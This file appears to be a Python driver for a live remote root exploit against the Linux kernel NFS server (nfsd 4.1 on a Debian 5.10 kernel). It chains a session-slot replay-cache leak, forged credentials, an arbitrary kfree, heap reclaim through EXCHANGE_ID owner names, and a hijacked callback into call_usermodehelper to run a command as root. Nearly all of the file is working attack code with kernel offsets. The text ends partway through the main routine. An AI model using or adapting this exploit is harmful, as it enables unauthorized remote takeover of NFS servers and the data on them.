#!/usr/bin/env python3
"""TF-2b -- LIVE remote-only end-game: `svc_xpt_user` callback of a freed
nfsd4_conn, on inst-3 (Debian 5.10.0-46-cloud-amd64, nfsd 4.1/TCP).

WHAT THIS FILE IS
  The live driver that turns the two proven halves into root:

    TF-2 (tf_inpage_findings.md): the armed-slot replay leaks the *absolute*
      address of every successor's `cr_group_info` in the same kmalloc-96 page
      (gi at blob+0x29+0x60k); the wire gives the slot index <-> page offset
      map (geometry of the record run + the mark-proven successor graph);
      free(known address) = one forged slot, reclaim(known address) = an
      EXCHANGE_ID client owner name, and `groups_equal()` is a content oracle
      on any 64-byte chunk we can forge a slot cred onto.

    TF-6 (tf_callback_findings.md): `close(socket X)` -> XPT_CLOSE ->
      svc_delete_xprt -> call_xpt_users -> list_del_init(A+0x18) ->
      (*(A+0x28))(A+0x18) == call_usermodehelper_exec_work(sub_info = A+0x18)
      with the three 64-byte payloads at A, A+0x40, A+0x80 (self-links,
      wait=UMH_WAIT_PROC, blocking command).

  The chain (wire only, no kcore/kallsyms decision anywhere):

    1. fill96 + 42-slot victim (prime AUTH_UNIX 14 gids, mark-then-disarm
       discovery, re-prime) -> wire index<->offset map -> arm the 0x00 writer
       -> blob: 40 successors' gi addresses -> a triplet P, P+0x40, P+0x80 of
       live 14-gid group_infos of this session.
    2. slide: pass-1 vote on the page+1 window of the top slot (t = 0xF60,
       4007 bytes of page+1) and of the 0x6C0 anchor; two agreeing windows.
    3. a full-page vehicle session (42 slots, AUTH_NULL) with three forged
       principals P+0x80, P+0x40, P at ascending slot index (kfree order).
    4. gate: is P still allocated? (one name + oracle)
    5. free P (the triplet slot's own gi) -> SEQUENCE on a pre-connected
       socket X -> nfsd4_conn at P -> wire gate: a second name must NOT land
       at P (it would if P were still free: page not active).
    6. ONE DESTROY of the vehicle frees P+0x80, P+0x40, P (freelist head P).
    7. three EXCHANGE_ID owner names in LIFO order name_A, name_S, name_T.
    8. close(X) -> root helper.  Proof: /srv/nfs/shared/p (written by the
       helper, uid 0, in the VM initial namespaces).

  TF_KC=1 only INSTRUMENTS (reads /proc/kcore + /proc/kallsyms before
  zf_exploit3 installs its hooks) and scores every step; it never feeds a
  decision.

USAGE
  sudo -n TF_KC=1 BOOT_ID=b1 python3 ./tf_live_endgame.py 10.0.3.50 2049 endgame
  sudo -n BOOT_ID=b1 python3 ./tf_live_endgame.py 10.0.3.50 2049 endgame
  sudo -n BOOT_ID=m1 python3 ./tf_live_endgame.py 10.0.3.50 2049 march
"""
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (HERE, ROOT):
    if _p not in sys.path:
        sys.path.insert(0, _p)

# ---------------------------------------------------------------- constants
CN = 0x40                     # kmalloc-64 object == sizeof(nfsd4_conn)
C64_FREEPTR = 0x20            # SLUB freepointer offset in kmalloc-64
SL_CRED = 0x08
SL_DATA = 0x47
OOB = 0x47
SLOT_SIZE = 0x48
SLOTS = 42
HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                           "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                                "2049"))
MODE = sys.argv[3] if len(sys.argv) > 3 else os.environ.get("TF_MODE",
                                                            "endgame")
KC_ON = os.environ.get("TF_KC", "0") in ("1", "yes", "true")
MARCH_ON = os.environ.get("TF_MARCH", "0") in ("1", "yes", "true") or \
    MODE == "march"
NO_TRIGGER = os.environ.get("TF_NO_TRIGGER", "0") in ("1", "yes", "true")
FILL = int(os.environ.get("FILL", "512"))
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
ANCHOR = int(os.environ.get("ANCHOR", "0x60"), 0)
PROOF = os.environ.get("TF_PROOF", "/srv/nfs/shared/p")
CMD = os.environ.get("TF_CMD", "/srv/nfs/shared/x")
NAME_BUDGET = int(os.environ.get("TF_NAME_BUDGET", "64"))
MARCH_BUDGET = int(os.environ.get("TF_MARCH_BUDGET", "128"))
DISC_MARKS = int(os.environ.get("TF_DISCOVER_MARKS", "48"))
ARM_DATALEN = int(os.environ.get("TF_ARM_DATALEN", "4096"))   # ARM_DATALEN
BOOT_ID = os.environ.get("BOOT_ID", "t%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL",
                       os.path.join(HERE, "tf_live_%s.jsonl" % BOOT_ID))
T0 = time.time()

# ------------------------------------------------- instrument (before import)
SYMS, KCF, SEGS, PAGE_OFF, VMEMMAP = {}, None, [], None, None


def _kc_segs(fh):
    hdr = fh.read(64)
    if hdr[:4] != b"\x7fELF":
        raise RuntimeError("not an ELF core")
    phoff = struct.unpack_from("<Q", hdr, 0x20)[0]
    phes = struct.unpack_from("<H", hdr, 0x36)[0]
    phnum = struct.unpack_from("<H", hdr, 0x38)[0]
    out = []
    for i in range(phnum):
        fh.seek(phoff + i * phes)
        ph = fh.read(phes)
        if struct.unpack_from("<I", ph, 0)[0] != 1:
            continue
        lo = struct.unpack_from("<Q", ph, 0x10)[0]
        sz = struct.unpack_from("<Q", ph, 0x28 if phes >= 56 else 0x20)[0]
        out.append((lo, lo + sz, struct.unpack_from("<Q", ph, 0x08)[0]))
    return out


def _kc_read(addr, n):
    for lo, hi, off in SEGS:
        if lo <= addr and addr + n <= hi:
            KCF.seek(off + (addr - lo))
            return KCF.read(n)
    raise ValueError("no PT_LOAD for %#x (%d B)" % (addr, n))


if not os.environ.get("TF_KC_OFF") and (KC_ON or MODE in ("probe",)):
    try:
        for _l in open("/proc/kallsyms"):
            _p = _l.split()
            if len(_p) >= 3:
                SYMS[_p[2]] = int(_p[0], 16)
        KCF = open("/proc/kcore", "rb")
        SEGS = _kc_segs(KCF)
        PAGE_OFF = struct.unpack("<Q", _kc_read(SYMS["page_offset_base"], 8))[0] \
            if "page_offset_base" in SYMS else None
        VMEMMAP = struct.unpack("<Q", _kc_read(SYMS["vmemmap_base"], 8))[0] \
            if "vmemmap_base" in SYMS else None
    except Exception as _e:                               # noqa: BLE001
        KCF, SEGS, PAGE_OFF, VMEMMAP = None, [], None, None
        SYMS = {}

import zf_exploit3 as Z                                   # noqa: E402
import zf_exploit5 as Z5                                  # noqa: E402
import chain2 as C2                                       # noqa: E402
import tf_callback_model as M                             # noqa: E402


# ------------------------------------------------------------------ logging
def log(msg=""):
    print("%7.2fs %s" % (time.time() - T0, msg), flush=True)


def rec(kind, **kw):
    d = dict(kind=kind, t=round(time.time() - T0, 3), boot=BOOT_ID, mode=MODE)
    d.update(kw)
    with open(JSONL, "a") as fh:
        fh.write(json.dumps(d, sort_keys=True, default=str) + "\n")
    log("[J] " + json.dumps(d, sort_keys=True, default=str))
    return d


def hx(v):
    return None if v is None else "%#x" % v


# --------------------------------------------------------------- instrument
class KC:
    """Verification only: never feeds a decision."""

    def __init__(self):
        self.on = bool(SEGS) and PAGE_OFF is not None
        self.dm_hi = (PAGE_OFF or 0) + 0x120000000
        self._near = {}

    def read(self, addr, n):
        return _kc_read(addr, n)

    def q(self, addr, off=0):
        return struct.unpack("<Q", self.read(addr + off, 8))[0]

    def canon(self, p):
        return p is not None and self.on and self.dm_hi > p >= PAGE_OFF \
            and p % 8 == 0

    def page(self, va):
        if not self.on:
            return None
        pfn = (va - PAGE_OFF) >> 12
        hdr = self.read(VMEMMAP + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF)

    def sess(self, sid):
        """Session struct by sessionid, validated by se_slots[] (42 slots)."""
        if not self.on:
            return None
        if sid in self._near:
            return self._near[sid]
        for lo, hi, off in SEGS:
            if not (0xffff800000000000 <= lo < 0xffffc00000000000):
                continue
            if hi - lo > 0x800000000:
                continue
            addr = lo
            while addr < hi:
                n = min(1 << 25, hi - addr)
                KCF.seek(off + (addr - lo))
                try:
                    data = KCF.read(n)
                except OSError:
                    addr += n
                    continue
                pos = 0
                while True:
                    i = data.find(sid, pos)
                    if i < 0:
                        break
                    cand = addr + i - 56
                    if cand >= 0xffff800000000000:
                        try:
                            sl = [self.q(cand + 176 + 8 * k) for k in range(SLOTS)]
                        except ValueError:
                            sl = []
                        if sl and all(sl) and len({a & ~0xFFF for a in sl}) <= 2:
                            self._near[sid] = cand
                            return cand
                    pos = i + 1
                addr += n
        return None


KCX = KC()


# ---------------------------------------------------------------- the leak
def blob_off(ot, oj):
    return (oj - ot) - OOB


def parse_rec(blob, ot, oj):
    o = blob_off(ot, oj)
    if o < 0 or o + SLOT_SIZE > len(blob):
        return None
    return Z.parse_slot_bytes(blob[o:o + SLOT_SIZE])


def replay(ch, sid, t, seqid=Z.MARKSEQ, cred=None, label="replay"):
    st, body, full = ch.cn.sequence(sid, seqid, 1, t, cred=cred, label=label)
    if st == Z.E_MISORDERED:
        st, body, full = ch.cn.sequence(sid, 0, 1, t, cred=cred, label=label)
    return st, body, full


def replay_window(ch, sid, t, label="window"):
    """A pure replay of slot t -> (blob, full).  Refuses anything but 11002."""
    st, body, full = replay(ch, sid, t, label=label)
    if st != Z.E_REPLAY_CACHE:
        raise Z.Abort("%s of slot %s -> %s: not the 11002 pure-read shape"
                      % (label, t, Z.status_name(st)))
    if len(full) < Z.BLOB_MIN:
        raise Z.Abort("%s: %d-byte reply" % (label, len(full)))
    shift = 80                                  # measured (2297/2297)
    blob = full[shift:shift + Z.BLOB_LEN]
    if len(blob) < Z.BLOB_LEN:
        blob = full[:Z.BLOB_LEN]
    return blob, full


def geometry_off(blob):
    """Absolute page offset of the armed slot, from the visible record run."""
    recs = Z.slot_records(blob)
    if not recs or not Z.grid_ok(recs):
        return None, len(recs)
    # the records start at the slot ABOVE the armed one (SUCC_IN_PAYLOAD)
    return Z.succ_off_from_records(len(recs)), len(recs)


def wire_map(ch, sid, nslots=SLOTS, tries=4):
    """index <-> page offset from the wire alone.

    One replay gives the *absolute* offset of its armed successor (the length
    of the record run pins 0xF60); the mark-proven successor graph propagates
    it to every other slot.  The map is accepted only when it is a bijection
    onto {0, 0x60, ..., 0xf60}."""
    succ = ch.succ_of(sid)
    pairs = [(s, t) for s, t in sorted(succ.items()) if t is not None]
    if not pairs:
        return None, None, dict(why="no proven pair")
    # lowest offsets first: the longest record run, hence the strongest vote
    best = None
    for k, (src, dst) in enumerate(pairs[:tries]):
        try:
            ch.arm_candidate(sid, src)
        except (Z.Abort, C2.Refuse) as exc:
            log("[M] arm of %s->%s refused: %s" % (src, dst, exc))
            continue
        try:
            blob, _f = replay_window(ch, sid, dst, label="map%d" % k)
        except Z.Abort as exc:
            log("[M] %s" % exc)
            continue
        off, nrec = geometry_off(blob)
        if off is None:
            log("[M] %s->%s: %d record(s), broken grid" % (src, dst, nrec))
            continue
        m, why = propagate(succ, dst, off, nslots)
        rec("wire_map", anchor_idx=dst, anchor_off=hx(off), records=nrec,
            mapped=len(m), why=why,
            complete=(len(m) == nslots and
                      sorted(m.values()) == [0x60 * i for i in range(nslots)]))
        if why == "ok":
            return m, blob, dict(anchor=dst, anchor_off=off, records=nrec)
        best = (m, blob, dict(anchor=dst, anchor_off=off, records=nrec, why=why))
    if best:
        return best
    return None, None, dict(why="no usable geometry")


def propagate(succ, at_idx, at_off, nslots):
    """BFS on the successor graph from (at_idx, at_off)."""
    edges = dict(succ)
    back = {}
    for w, t in succ.items():
        if t is not None:
            back.setdefault(t, []).append(w)
    off = {at_idx: at_off}
    todo = [at_idx]
    while todo:
        i = todo.pop()
        t = edges.get(i)
        if t is not None and t not in off:
            off[t] = off[i] + Z.SLOT_STRIDE
            todo.append(t)
        for w in back.get(i, ()):
            if w not in off:
                off[w] = off[i] - Z.SLOT_STRIDE
                todo.append(w)
    vals = sorted(off.values())
    if len(off) != nslots:
        return off, "%d/%d mapped" % (len(off), nslots)
    if len(set(vals)) != nslots:
        return off, "duplicate offset"
    if vals[0] < 0 or vals[-1] > Z.SLOT_TOP_OFF:
        return off, "offset out of the page (%#x..%#x)" % (vals[0], vals[-1])
    if vals != [0x60 * i for i in range(nslots)]:
        return off, "not the 0x60 grid"
    return off, "ok"


# ------------------------------------------------------------------ oracle
def tag_short_gi(gi, uid, gid):
    t = bytearray(42)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, uid & 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, gid & 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi & 0xFFFFFFFFFFFFFFFF)
    return bytes(t)


def arm_for(ch, sid, w, t, gi, uid, gid, label, datalen=None):
    st1 = ch.store(sid, w, C2.build_arm(datalen or ARM_DATALEN), label + "1",
                   succ_idx=t)
    if st1 not in Z.STORE_OK:
        raise Z.Abort("%s: arm store 1 -> %s" % (label, Z.status_name(st1)))
    st2 = ch.store(sid, w, tag_short_gi(gi, uid, gid), label + "2", succ_idx=t)
    if st2 not in Z.STORE_OK:
        raise Z.Abort("%s: arm store 2 -> %s" % (label, Z.status_name(st2)))
    return st1, st2


def oracle(ch, sid, w, t, G, uid, gid, gids, label="oracle"):
    """forge sl_cred = (uid, gid, G) at slot t, replay with AUTH_UNIX(uid,gid,
    gids): 11002 iff every compared byte at G matches.  Non-destructive."""
    arm_for(ch, sid, w, t, G, uid, gid, label + "_arm")
    cred = Z.cred_unix(uid, gid, sorted(gids), host=b"tf2b")
    st, _b, _f = replay(ch, sid, t, cred=cred, label=label)
    if st == Z.E_REPLAY_CACHE:
        out = True
    elif st == Z.E_FALSE_RETRY:
        out = False
    else:
        out = None
    rec("oracle", label=label, G=hx(G), uid=uid, gid=gid, ngids=len(gids),
        status=st, name=Z.status_name(st), match=out)
    return out, st


def owner_name(nonce, gids):
    nm = bytearray(CN)
    nm[0:4] = struct.pack("<I", nonce & 0xFFFFFFFF)
    struct.pack_into("<I", nm, 4, len(gids))
    for k, g in enumerate(gids):
        struct.pack_into("<I", nm, 8 + 4 * k, g & 0xFFFFFFFF)
    return bytes(nm)


def xid(sock, name, label="xid"):
    body = (Z.p32(Z.OP_EXCHANGE_ID) + Z.p64(int.from_bytes(os.urandom(8), "big"))
            + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
    st, rb, _f = sock.call(Z.compound(b"", [body]), label=label)
    st2, ops = Z.walk(rb)
    return st2, (ops[0][1] if ops else None)


# --------------------------------------------------------- free primitives
def seq_cands(ch, sid, idx):
    tracked = ch.seqid.get((sid, idx))
    out = []
    if tracked is not None:
        out += [tracked, tracked + 1]
    out += [1, 2, 3, 4, 5, 6, 0, Z.MARKSEQ, (Z.MARKSEQ + 1) & 0xFFFFFFFF,
            7, 8, 9, 10, 11, 12]
    seen, uniq = set(), []
    for q in out:
        if q not in seen:
            seen.add(q)
            uniq.append(q)
    return uniq


def store_sweep(ch, sid, idx, tag, label, cachethis, sock=None):
    """One SEQUENCE with a seqid sweep.  A wrong value is an inert 10063, an
    equal one is the inert replay branch; only sl_seqid+1 stores."""
    tried = []
    for q in seq_cands(ch, sid, idx):
        op = Z.op_sequence(sid, q, cachethis, idx)
        if sock is None:
            st = ch.cn.call([op], tag=tag, label=label)[0]
        else:
            st = sock.call(Z.compound(tag, [op]), label=label)[0]
        tried.append([q, st])
        if st == Z.E_OK:
            ch.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            return st, q, tried
        if st not in (Z.E_MISORDERED, Z.E_FALSE_RETRY, Z.E_REPLAY_CACHE,
                      Z.E_REP_TOO_BIG_TO_CACHE):
            break
    return (tried[-1][1] if tried else None), None, tried


def free_slot(ch, sid, idx, label="free"):
    """cachethis=0 SEQUENCE: nfsd4_store_cache_entry -> free_svc_cred ->
    put_group_info/kfree(cr_principal) of THAT slot's cred."""
    return store_sweep(ch, sid, idx, b"", label, 0)


def kfree_via_forge(ch, sid, w, t, addr, label="kfree"):
    """kfree(addr) with two stores on one mark-proven pair: forge the
    successor's cr_principal = addr (cr_group_info 0), then a store on the
    successor itself runs free_svc_cred() on it.  Empty tag: no copy."""
    off = ch.offmap.get((sid, w))
    if off is not None and not Z.copy_fits(off, Z.ARM_COPY):
        raise Z.Abort("forge from %#x would spill" % off)
    st1, q1, _t = store_sweep(ch, sid, w, C2.build_forge(addr), label + "_f", 1)
    if st1 != Z.E_OK:
        raise Z.Abort("%s: forge store -> %s" % (label, Z.status_name(st1)))
    st2, q2, _t2 = store_sweep(ch, sid, t, b"", label + "_k", 0)
    rec("kfree", label=label, addr=hx(addr), w=w, t=t, forge=st1, free=st2,
        seqids=[hx(q1), hx(q2)])
    return st2


# -------------------------------------------------------------------- victim
def build_victim(ch, args, index=0):
    if index == 0:
        ch.fill96(why="before the TF-2b victim")
    found = ch.p1_victim(index)
    sid = ch.vsid
    rec("victim", sid=sid.hex(), ident=ch.ident.tag, pairs=found,
        marks=ch.marks, probes=ch.probes, gid_base=ch.ident.gid_base,
        uid_base=Z.UID_BASE, primed=SLOTS)
    if KCX.on:
        sl = KCX.sess(sid)
        if sl:
            kaddrs = [KCX.q(sl + 176 + 8 * k) for k in range(SLOTS)]
            rec("kc_slots", page=hx(kaddrs[0] & ~0xFFF),
                single_page=len({a & ~0xFFF for a in kaddrs}) == 1)
        else:
            rec("kc_slots", why="session not found in kcore")
    return sid


def anchor_pair(ch, sid, offmap, ot):
    """(w, t) indices for the anchor at page offset ot."""
    idx_of = {o: i for i, o in offmap.items()}
    t = idx_of.get(ot)
    w = idx_of.get(ot - Z.SLOT_STRIDE)
    if t is None or w is None:
        return None, None
    if ch.succ_of(sid).get(w) != t:
        if ch.discover_pair(sid, w, SLOTS) is None:
            return w, None
    return w, t


def gradient_blob(ch, sid, offmap, ot):
    w, t = anchor_pair(ch, sid, offmap, ot)
    if t is None:
        raise Z.Abort("anchor pair at %#x not proven" % ot)
    if ch.armed is None or ch.armed.get("t") != t:
        ch.arm_candidate(sid, w)
    blob, full = replay_window(ch, sid, t, label="blob%#x" % ot)
    off, nrec = geometry_off(blob)
    rec("blob", anchor=hx(ot), w=w, t=t, records=nrec, geo_off=hx(off),
        reply=len(full), blob_len=len(blob))
    if off is not None and off != ot:
        raise Z.Abort("blob at %#x says its successor sits at %#x: the wire "
                      "map is wrong" % (ot, off))
    ch.armed = dict(sid=sid, w=w, t=t, seqid=Z.MARKSEQ, status=Z.E_REPLAY_CACHE)
    return blob, w, t


def triplets_from_blob(blob, offmap, ot):
    recs = {}
    for oj in sorted(offmap.values()):
        if oj <= ot:
            continue
        r = parse_rec(blob, ot, oj)
        if r and r["gi"] and (r["gi"] >> 48) == 0xFFFF and not (r["gi"] & 0x3F):
            recs[oj] = (r["gi"], offmap_idx(offmap, oj))
    out = []
    gis = {g: (o, i) for o, (g, i) in recs.items()}
    for P, (o1, i1) in sorted(gis.items()):
        if P & 0x3F or (P & 0xFFF) + 0x80 + CN > 0x1000:
            continue
        if P + 0x40 in gis and P + 0x80 in gis:
            out.append(dict(P=P, offs=[o1, gis[P + 0x40][0], gis[P + 0x80][0]],
                            idx=[i1, gis[P + 0x40][1], gis[P + 0x80][1]]))
    return out, recs


def offmap_idx(offmap, oj):
    for i, o in offmap.items():
        if o == oj:
            return i
    return None


def pick_anchor(ch, sid, offmap, min_above=3):
    """Lowest page offset with a mark-proven writer and enough successors."""
    idx_of = {o: i for i, o in offmap.items()}
    offs = sorted(offmap.values())
    for ot in offs:
        w_off = ot - Z.SLOT_STRIDE
        if ot <= 0 or w_off not in idx_of or ot not in idx_of:
            continue
        if not Z.copy_fits(w_off, Z.ARM_COPY):
            continue
        if len([o for o in offs if o > ot]) < min_above:
            continue
        w, t = idx_of[w_off], idx_of[ot]
        if ch.succ_of(sid).get(w) != t:
            if ch.discover_pair(sid, w, SLOTS) is None:
                continue
        return ot, w, t
    return None, None, None


def free_pair(ch, sid, offmap, exclude):
    """A mark-proven pair (w,t) of this victim whose slots we may clobber."""
    idx_of = {o: i for i, o in offmap.items()}
    for o in sorted(offmap.values()):
        if o <= 0 or (o - Z.SLOT_STRIDE) not in idx_of:
            continue
        w, t = idx_of[o - Z.SLOT_STRIDE], idx_of[o]
        if w in exclude or t in exclude:
            continue
        if ch.succ_of(sid).get(w) != t:
            continue
        if not Z.copy_fits(o - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        return w, t
    raise Z.Abort("no free (w,t) pair outside %s" % sorted(exclude))


def free_pairs(ch, sid, offmap, exclude, k):
    """k distinct mark-proven pairs whose two slots we may clobber."""
    idx_of = {o: i for i, o in offmap.items()}
    out = []
    ex = set(exclude)
    for o in sorted(offmap.values()):
        if len(out) >= k:
            break
        if o <= 0 or (o - Z.SLOT_STRIDE) not in idx_of:
            continue
        w, t = idx_of[o - Z.SLOT_STRIDE], idx_of[o]
        if w in ex or t in ex:
            continue
        if ch.succ_of(sid).get(w) != t:
            continue
        if not Z.copy_fits(o - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        out.append((w, t))
        ex.update((w, t))
    Z.need(len(out) == k, "only %d/%d usable (w,t) pair(s)", len(out), k)
    return out


def vote_windows(ch, sid, offmap):
    """Pass-1 slide vote on the page+1 part of the leak.  Independent of GI
    co-location: a page+1 that carries filp/kobject text pointers votes."""
    wins = []
    idx_of = {o: i for i, o in offmap.items()}
    # the armed slot t exposes [t+0x47, +4096): t = 0xF60 gives the whole
    # page+1 (4007 B), every other anchor the same page, less of it.
    for ot in (0xF60, 0xF00, Z.ARM_OFF_ALT, 0xDE0):
        if ot not in idx_of or (ot - Z.SLOT_STRIDE) not in idx_of:
            continue
        if not Z.copy_fits(ot - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        try:
            w, t = anchor_pair(ch, sid, offmap, ot)
            if t is None:
                continue
            ch.arm_candidate(sid, w)
            blob, full = replay_window(ch, sid, t, label="slide%#x" % ot)
        except (Z.Abort, C2.Refuse) as exc:
            log("[S] window %#x unavailable: %s" % (ot, exc))
            continue
        ch.armed = dict(sid=sid, w=w, t=t, seqid=Z.MARKSEQ,
                        status=Z.E_REPLAY_CACHE)
        page1 = 0x1000 - (ot + OOB)
        if KCX.on:
            sl0 = KCX.sess(sid)
            if sl0:
                base = KCX.q(sl0 + 176) & ~0xFFF
                p1 = KCX.read(base + 0x1000, 0x1000)
                lo, hi = 0xffffffff80000000, 0xffffffffc0000000
                n_txt = sum(1 for i in range(0, 0xFF8, 8)
                            if lo <= struct.unpack_from("<Q", p1, i)[0] < hi)
                off = len(blob) - 0x1000 + 0x1000  # 4096-byte blob
                seg = blob[0x1000 - (0x59 if ot == 0xF60 else 0):]
                kc1 = p1
                n_eq = sum(1 for a, b in zip(seg[:len(kc1)], kc1) if a == b)
                rec("kc_slide_window", anchor=hx(ot), page1_text_words=n_txt,
                    blob_page1_eq=n_eq, blob_page1_len=len(seg),
                    page1_head=p1[:48].hex())
        sl, info = Z.vote_slide(blob, ch.p.slide_profile, blind=False)
        rec("slide_window", anchor=hx(ot), page1_bytes=page1,
            accept=(sl is not None), slide=None if sl is None else hx(sl),
            hits=info.get("best_hits"), second=info.get("second"),
            words=info.get("n_words"), reason=info.get("reason"),
            truth=hx(_slide_truth()))
        wins.append((ot, sl))
        acc = [x for _o, x in wins if x is not None]
        if acc:
            if len(acc) >= 2 and acc[0] != acc[1]:
                rec("slide_conflict", votes=[hx(x) for x in acc])
                return None, dict(conflict=True)
            return acc[0], dict(windows=[hx(o) for o, _s in wins],
                                accepts=len(acc))
    return None, dict(windows=[hx(o) for o, _s in wins], accepts=0)


# ------------------------------------------------------------------- vehicle
def build_vehicle(ch, tag="veh"):
    n = SLOTS
    sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, n, "create_" + tag)
    Z.need(cached == Z.MAXRESP_CACHED and reqs >= n,
           "%s: granted cached=%d maxreqs=%d", tag, cached, reqs)
    ok = ch.prime_null(sid, n)
    Z.need(ok >= n - 2, "%s: only %d/%d slots primed", tag, ok, n)
    succ = {i: None for i in range(n)}
    ch.succm[sid] = succ
    ch.pairs[sid] = []
    ch.discover(sid, n, succ)
    off, blob, info = wire_map(ch, sid, n)
    Z.need(off is not None, "%s: no wire map (%s)", tag, info)
    ch.map_offsets(sid, off)
    rec("vehicle", tag=tag, sid=sid.hex(), pairs=sum(
        1 for t in succ.values() if t is not None), map=len(off))
    return dict(tag=tag, sid=sid, n=n, succ=succ, off=off, forged={})


def vehicle_plan(veh):
    """anchor = the lowest mapped successor; 3 victims above anchor+0x60,
    principals assigned in ascending slot index (== the DESTROY kfree order)."""
    sid, succ, off = veh["sid"], veh["succ"], veh["off"]
    pairs = [(s, t) for s, t in sorted(succ.items())
             if t is not None and off.get(t) is not None and off.get(s) is not None]
    Z.need(len(pairs) >= 4, "%s: only %d mapped pair(s)", veh["tag"], len(pairs))
    pairs.sort(key=lambda p: off[p[1]])
    anchor_src, anchor = pairs[0]
    d_off = off[anchor] - Z.SLOT_STRIDE
    Z.need(off[anchor_src] == d_off, "%s: anchor writer offset mismatch", veh["tag"])
    pool = [(s, t) for (s, t) in pairs
            if t != anchor and s != anchor_src
            and off[t] >= d_off + Z.VICTIM_MIN_MARGIN]
    Z.need(len(pool) >= 3, "%s: only %d usable victim(s)", veh["tag"], len(pool))
    pool.sort(key=lambda p: p[1])                      # ascending SLOT INDEX
    chosen = pool[:3]
    Z.need(len({p[1] for p in chosen}) == 3 and len({p[0] for p in chosen}) == 3,
           "%s: pairs are not disjoint", veh["tag"])
    for s, t in chosen:
        Z.need(s not in {p[1] for p in chosen}, "%s: a forge writer is a victim",
               veh["tag"])
    Z.need(d_off <= Z.ARM_D_MAX_FOR3, "%s: d=%#x above the 3-forge limit",
           veh["tag"], d_off)
    return dict(anchor=anchor, anchor_src=anchor_src, d_off=d_off,
                plan=[dict(src=s, dst=t, off=off[t]) for s, t in chosen])


def vehicle_forge(ch, veh, vp, principals):
    sid = veh["sid"]
    plan = vp["plan"]
    Z.need(len(principals) == len(plan), "principal count")
    for p, addr in zip(plan, principals):
        st = ch.store(sid, p["src"], C2.build_forge(addr), "forge",
                      succ_idx=p["dst"])
        Z.need(st == Z.E_OK, "%s: forge store -> %s", veh["tag"],
               Z.status_name(st))
        p["addr"] = addr
        veh["forged"][p["dst"]] = addr
        ch.armed_log = [x for x in ch.armed_log
                        if not (x["sid"] == sid and x["w"] == p["src"])]
        log("[V] forge slot %d (off %#x) via writer %d: cr_principal=%#x"
            % (p["dst"], p["off"], p["src"], addr))
    return plan


def vehicle_verify(ch, veh, vp):
    """Wire-only: arm the anchor, replay it and decode the three forged
    records out of the window (7 fields each), then check every visible
    record's cred is free-path safe (gi == 0)."""
    sid = veh["sid"]
    anchor, asrc = vp["anchor"], vp["anchor_src"]
    ch.arm_candidate(sid, asrc)
    blob, _full = replay_window(ch, sid, anchor, label="vfy")
    a_off = veh["off"][anchor]
    wm = Z.window_mod(a_off)
    good, bad = 0, []
    for dst, addr in sorted(veh["forged"].items()):
        o = veh["off"][dst] - wm
        if not (0 <= o and o + SLOT_SIZE <= len(blob)):
            bad.append("victim %d not visible" % dst)
            continue
        r = Z.parse_slot_bytes(blob[o:o + SLOT_SIZE])
        probs = Z.victim_record_ok(r, addr)
        if probs:
            bad.append("%d: %s" % (dst, probs))
        else:
            good += 1
    recs = Z.slot_records(blob)
    for r in recs:
        ok, why = Z.record_cred_safe(r, set(veh["forged"].values()))
        if not ok:
            bad.append("off %#x: %s" % (wm + r["o"], why))
    census = dict(n=len(recs), gi_set=sum(1 for r in recs if r["gi"]),
                  null_uid=sum(1 for r in recs if r["uid"] == 0xFFFFFFFF),
                  flavor1=sum(1 for r in recs if r["flavor"] == 1),
                  flavor0=sum(1 for r in recs if r["flavor"] == 0),
                  init=sum(1 for r in recs
                           if r["flags"] & C2.NFSD4_SLOT_INITIALIZED))
    rec("vehicle_verify", tag=veh["tag"], good=good, records=len(recs),
        bad=bad, gate=not bad, census=census,
        first=[r["raw"].hex() for r in recs[:3]])
    Z.need(not bad, "%s: forge verification failed: %s", veh["tag"], bad)
    return True


def vehicle_disarm(ch, veh):
    """Disarm every armed slot (the forged creds must survive: no store)."""
    left = 0
    forged_dst = set(veh["forged"])
    for a in list(ch.armed_log):
        if a["sid"] != veh["sid"]:
            continue
        if a.get("t") in forged_dst:
            continue
        try:
            st = ch.store(a["sid"], a["w"], Z.build_disarm(), "disarm",
                          succ_idx=a.get("t"))
        except (Z.Abort, C2.Refuse) as exc:
            log("[V] disarm of %s failed: %s" % (a.get("w"), exc))
            left += 1
            continue
        if st in Z.STORE_TOLERANT:
            ch.armed_log = [x for x in ch.armed_log
                            if not (x["sid"] == a["sid"] and x["w"] == a["w"])]
        else:
            left += 1
    rec("vehicle_disarm", tag=veh["tag"], left=left)
    Z.need(left == 0, "%s: %d slot(s) still armed", veh["tag"], left)


def vehicle_destroy(ch, veh):
    st, body, _f = ch.cn.call([Z.p32(Z.OP_DESTROY) + veh["sid"]],
                              label="veh_destroy")
    s2 = Z.walk(body)[0]
    rec("vehicle_destroy", tag=veh["tag"], rpc=st, status=s2,
        order=[hx(veh["forged"][d]) for d in sorted(veh["forged"])])
    Z.need(st == Z.E_OK and s2 == 0, "%s: DESTROY -> %s/%s", veh["tag"], st, s2)


# ------------------------------------------------------------------ the run
def run_endgame(ch, args):
    # ---- 1. victims until one page+1 window votes the slide --------------
    ch.p0()
    maxv = int(os.environ.get("TF_VICTIMS", "15"))
    if os.environ.get("TF_SLIDE_FORCE"):
        maxv = 1
    sid = offmap = slide = None
    sv = {}
    for k in range(maxv):
        try:
            sid = build_victim(ch, args, index=k)
        except (Z.Abort, C2.Refuse) as exc:
            rec("victim_skip", k=k, why=str(exc)[:200])
            continue
        offmap, blob0, info = wire_map(ch, sid)
        if offmap is None:
